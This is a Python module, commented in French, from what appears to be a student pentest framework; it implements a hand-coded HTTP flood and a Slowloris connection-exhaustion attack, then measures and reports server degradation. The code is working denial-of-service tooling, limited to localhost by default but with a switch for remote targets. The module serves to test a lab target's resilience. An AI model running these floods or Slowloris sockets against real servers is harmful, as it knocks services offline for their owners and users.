"""
Test de résistance (stress / DoS) — À N'UTILISER QUE SUR VOTRE CIBLE DE LAB
(l'app vulnérable fournie, en localhost). Lancer ça sur un serveur tiers est
illégal et hors sujet pour le projet (cf. note légale du README).

Le but n'est PAS de mettre une machine à genoux, mais de MESURER et RAPPORTER
un comportement : l'absence de protection (rate limiting, timeouts, limite de
connexions) se traduit par une dégradation mesurable sous charge.

Deux techniques, codées à la main (pas d'outil externe) :

  1. Flood HTTP (inondation applicative, cf. cours : « HTTP flood ») :
     beaucoup de requêtes concurrentes ; on compare le temps de réponse et le
     taux d'échec à une mesure « au repos ».

  2. Slowloris (épuisement de connexions) : on ouvre des sockets et on envoie
     les en-têtes HTTP un octet à la fois, très lentement, sans jamais finir
     la requête. Un serveur qui garde une connexion par requête (modèle
     thread/process, ex. Apache préfork) voit son pool saturé avec très peu de
     trafic. On mesure si le serveur reste joignable pour un client normal
     pendant l'attaque. Les connexions sont refermées proprement à la fin.

Garde-fou : par défaut, seules les cibles locales sont acceptées
(allow_remote=False). Volumes volontairement raisonnables.
"""

import socket
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

from core.context import get_context
from core.http import HttpClient
from core.module_base import AttackModule
from core.taxonomy import vuln, info

LOCAL_TARGETS = {"127.0.0.1", "localhost", "0.0.0.0", "::1"}


class DosStress(AttackModule):
    name = "dos_stress"
    description = "Résistance DoS : flood HTTP + Slowloris maison, avec mesure de la dégradation (lab uniquement)"
    order = 90
    category = "Résilience"
    default = False      # décoché par défaut dans la GUI (attaque bruyante)
    options_schema = [
        {"name": "requests", "label": "Requêtes (flood)", "type": "number", "default": 400},
        {"name": "concurrency", "label": "Connexions simultanées", "type": "number", "default": 50},
        {"name": "slowloris", "label": "Test Slowloris", "type": "checkbox", "default": True},
        {"name": "slow_sockets", "label": "Sockets Slowloris", "type": "number", "default": 150},
        {"name": "allow_remote", "label": "Autoriser cible distante (DANGER)", "type": "checkbox", "default": False},
    ]

    def run(self, target, options):
        ctx = get_context(options, target)
        allow_remote = options.get("allow_remote", False)
        if target not in LOCAL_TARGETS and not target.startswith("127.") and not allow_remote:
            return [info("Test DoS bloqué (cible non locale)",
                         "Par sécurité, ce module ne tourne que sur localhost. Activez « allow_remote » "
                         "uniquement sur une cible dont vous avez explicitement l'autorisation de test.")]
        client = HttpClient(timeout=float(options.get("timeout", 5)))
        bases = ctx.get_web_bases(options, client)
        if not bases:
            return [info("Aucun service HTTP à tester")]
        base = bases[0]
        parts = urllib.parse.urlsplit(base)
        host = parts.hostname
        port = parts.port or (443 if parts.scheme == "https" else 80)
        findings = [self._flood(ctx, base, options)]
        if options.get("slowloris", True) and parts.scheme == "http":
            findings.append(self._slowloris(ctx, host, port, base, options))
        return findings

    # ------------------------------------------------------------------
    def _one(self, url, timeout):
        c = HttpClient(timeout=timeout)
        r = c.get(url)
        return r.elapsed, (r.status != 0)

    def _flood(self, ctx, base, options):
        url = base + "/"
        total = int(options.get("requests", 400))
        concurrency = int(options.get("concurrency", 50))
        timeout = float(options.get("timeout", 5))

        baseline, ok = self._one(url, timeout)
        if not ok:
            return info("Cible injoignable", f"{url} ne répond pas avant le test.")
        ctx.log(f"Flood HTTP : {total} requêtes, {concurrency} en parallèle (repos {baseline*1000:.0f} ms)")

        durations, failures = [], 0
        t0 = time.time()
        with ThreadPoolExecutor(max_workers=concurrency) as pool:
            for dur, success in pool.map(lambda _: self._one(url, timeout), range(total)):
                durations.append(dur)
                failures += (not success)
        wall = time.time() - t0
        durations.sort()
        avg = sum(durations) / len(durations)
        p95 = durations[int(len(durations) * 0.95) - 1]
        fail_rate = failures / total
        rps = total / max(wall, 0.01)

        ev = (f"Requêtes : {total} en {wall:.1f}s (~{rps:.0f} req/s)\n"
              f"Temps au repos : {baseline*1000:.0f} ms\n"
              f"Temps moyen sous charge : {avg*1000:.0f} ms (p95 : {p95*1000:.0f} ms)\n"
              f"Échecs : {failures}/{total} ({fail_rate*100:.0f}%)\n"
              f"Ralentissement : x{avg/max(baseline,0.001):.1f}")
        if fail_rate > 0.15 or avg > baseline * 4:
            return vuln("dos_flood", "Dégradation sous charge (flood HTTP)",
                        description="Sous un flot de requêtes concurrentes, le temps de réponse explose et/ou des "
                                    "requêtes échouent : aucune limitation de débit ni file d'attente efficace. "
                                    "Un attaquant peut rendre le service indisponible (A06/CWE-770).",
                        evidence=ev, url=base)
        # pas de rate limiting non plus = on a pu envoyer autant sans blocage
        if rps > 50 and fail_rate < 0.05:
            return vuln("dos_flood", "Aucune limitation de débit (rate limiting)",
                        description=f"{total} requêtes ont été servies à ~{rps:.0f} req/s sans aucun blocage ni "
                                    "ralentissement volontaire : rien ne freine un flood applicatif.",
                        evidence=ev, url=base)
        return info("Cible stable sous charge (flood)", "Le serveur a absorbé la charge sans dégradation nette.", ev)

    # ------------------------------------------------------------------
    def _slowloris(self, ctx, host, port, base, options):
        n = int(options.get("slow_sockets", 150))
        duration = float(options.get("slow_duration", 8))
        ctx.log(f"Slowloris : ouverture de {n} connexions lentes vers {host}:{port}")
        sockets, opened = [], 0
        for _ in range(n):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((host, port))
                s.send(f"GET /?{opened} HTTP/1.1\r\n".encode())
                s.send(f"Host: {host}\r\n".encode())
                s.send(b"User-Agent: Mozilla/5.0\r\n")
                s.send(b"Accept: text/html\r\n")
                sockets.append(s)
                opened += 1
            except OSError:
                break

        # pendant l'attaque : un client normal arrive-t-il à se connecter ?
        probe_times, probe_fail = [], 0
        end = time.time() + duration
        while time.time() < end:
            for s in list(sockets):
                try:
                    s.send(b"X-a: b\r\n")           # en-tête bidon, requête jamais finie
                except OSError:
                    sockets.remove(s)
            t = time.time()
            try:
                c = HttpClient(timeout=4)
                r = c.get(base + "/")
                probe_times.append(time.time() - t)
                probe_fail += (r.status == 0)
            except Exception:
                probe_fail += 1
            time.sleep(1)

        alive = len(sockets)
        for s in sockets:                            # on referme proprement
            try:
                s.close()
            except OSError:
                pass

        probes = len(probe_times) + probe_fail
        avg_probe = (sum(probe_times) / len(probe_times)) if probe_times else 0
        ev = (f"Connexions lentes maintenues : {opened} ouvertes, {alive} encore vivantes en fin de test\n"
              f"Sondes « client normal » pendant l'attaque : {probes}, dont {probe_fail} en échec\n"
              f"Temps de réponse moyen d'un client normal : {avg_probe*1000:.0f} ms")
        if probe_fail > 0 or avg_probe > 2:
            return vuln("dos_slowloris", "Vulnérable à Slowloris (épuisement de connexions)",
                        description="En gardant des connexions ouvertes avec des requêtes jamais terminées (très peu "
                                    "de bande passante), on empêche un client légitime d'être servi : le pool de "
                                    "connexions est saturé. Typique d'un serveur à modèle thread/connexion sans "
                                    "timeout court sur les en-têtes (A06/CWE-400).",
                        evidence=ev, url=base)
        return info("Résistance à Slowloris correcte",
                    "Le serveur a continué à répondre aux clients normaux pendant l'attaque "
                    "(timeouts courts ou serveur événementiel).", ev)
